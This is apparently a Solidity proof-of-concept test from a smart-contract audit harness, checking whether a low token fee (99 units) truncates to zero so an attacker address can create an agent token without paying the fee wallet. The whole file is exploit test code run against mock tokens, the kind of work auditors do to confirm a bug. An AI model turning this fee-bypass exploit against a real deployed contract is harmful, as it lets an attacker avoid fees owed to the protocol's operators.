// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9118_L02_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 99);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );

        // Hypothesis: cost 99 truncates to zero, so fee wallet receives nothing.
        uint256 feeBal = mockToken.balanceOf(FEE_WALLET);
        assertEq(feeBal, 0, "fee was charged, no truncation-to-zero");
    }
}
